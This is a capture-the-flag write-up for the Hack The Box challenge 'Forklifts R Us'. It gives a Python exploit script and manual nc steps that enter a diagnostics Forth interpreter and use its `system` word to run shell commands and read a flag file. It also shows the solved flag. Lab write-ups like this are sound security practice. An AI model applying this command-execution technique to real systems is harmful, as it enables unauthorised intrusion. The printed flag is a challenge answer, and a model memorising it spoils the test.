# POC :  Forklifts R Us (HTB Challenge)

**Challenge:** Forklifts R Us  
**Target:** `154.57.164.68:31687`  
**Flag:** `HTB{r3d3f1n3_r34l1ty_w1th_f0rth}`  
**Author:** ktito254  

---

## 1. Summary

This PoC demonstrates that selecting menu option 3 ("Diagnostic tests") enters a Forth interpreter exposing a `system` word, which yields arbitrary shell command execution. The PoC connects, enters the interpreter, and reads `/home/ctf/flag.txt`.

---

## 2. Requirements

- Python 3 (standard library only: `socket`)
- Network reachability to `154.57.164.68:31687`

---

## 3. Exploit Script

**File:** `solve.py`

```python
#!/usr/bin/env python3
"""
Forklifts R Us :  HTB Challenge PoC / Solver

Connects to the management console, selects option 3 (Diagnostic tests)
to enter the Forth interpreter, then uses `s" <cmd>" system` to execute
cat /home/ctf/flag.txt and retrieve the flag.

Note: Forth's s"..." terminates at the first `"` character, so shell
commands must not contain embedded double quotes.
"""

import socket
import sys

HOST = "154.57.164.68"
PORT = 31687


def recv_until_timeout(sock, wait=1.0):
    """Read all available data from the socket until quiet for `wait` seconds."""
    import time
    sock.settimeout(0.3)
    chunks = []
    deadline = time.time() + wait
    last_data = time.time()
    while time.time() < deadline:
        try:
            data = sock.recv(4096)
        except socket.timeout:
            if time.time() - last_data > wait:
                break
            continue
        if not data:
            break
        chunks.append(data)
        last_data = time.time()
    sock.settimeout(5)
    return b"".join(chunks).decode(errors="replace")


def solve():
    with socket.create_connection((HOST, PORT), timeout=10) as s:
        # Banner / menu
        banner = recv_until_timeout(s, 1.0)
        print("[*] Banner/menu received:")
        print(banner.strip())

        # Select option 3 -> Forth interpreter
        print("[*] Selecting menu option 3 (Diagnostic tests)...")
        s.sendall(b"3\n")
        diag = recv_until_timeout(s, 2.0)
        print(diag.strip())

        # Confirm we are in Forth by executing whoami
        print("[*] Testing system word with 'whoami'...")
        s.sendall(b's" whoami" system\n')
        whoami = recv_until_timeout(s, 1.0)
        print(whoami.strip())

        # Read the flag
        print("[*] Reading /home/ctf/flag.txt via system()...")
        s.sendall(b's" cat /home/ctf/flag.txt" system\n')
        flag_out = recv_until_timeout(s, 1.5)
        print(flag_out.strip())

        # Extract flag for convenience
        import re
        m = re.search(r"HTB\{[^}]+\}", flag_out)
        if m:
            print("\n[+] FLAG: %s" % m.group(0))
            return m.group(0)
        else:
            print("\n[-] Flag not found in output.")
            return None


if __name__ == "__main__":
    flag = solve()
    sys.exit(0 if flag else 1)
```

---

## 4. How to Run

```bash
chmod +x solve.py
python3 solve.py
```

Expected (truncated) output:

```
[*] Banner/menu received:
--------------------------------------------------------------------------------
Forklifts R Us -- We Stack 'm High!
...
Management console:
1. Push crates
2. Drop crates
3. Diagnostic tests
>
[*] Selecting menu option 3 (Diagnostic tests)...
Performing self-diagnostic checks, standby.....
Fourth error code triggered, please refer to manual how to proceed.
Use 'diag-complete' to restart forklift.

[*] Testing system word with 'whoami'...
ctf

[*] Reading /home/ctf/flag.txt via system()...
HTB{r3d3f1n3_r34l1ty_w1th_f0rth}

[+] FLAG: HTB{r3d3f1n3_r34l1ty_w1th_f0rth}
```

---

## 5. Manual Verification Steps

```bash
$ nc 154.57.164.68 31687
> 3
s" whoami" system
ctf
s" cat /home/ctf/flag.txt" system
HTB{r3d3f1n3_r34l1ty_w1th_f0rth}
```

---

## 6. Payload Constraints

- Forth's `s"..."` ends at the first `"`. Do not include double quotes inside the shell command string.
- `system` consumes `( c-addr u )`, exactly what `s"..."` pushes, so no stack manipulation is needed.
- Commands run as user `ctf`; avoid paths requiring root (e.g. `/root/`, `/etc/shadow`).

---

## 7. Result

The PoC reliably retrieves the flag:

```
HTB{r3d3f1n3_r34l1ty_w1th_f0rth}
```

Challenge marked solved on Hack The Box.
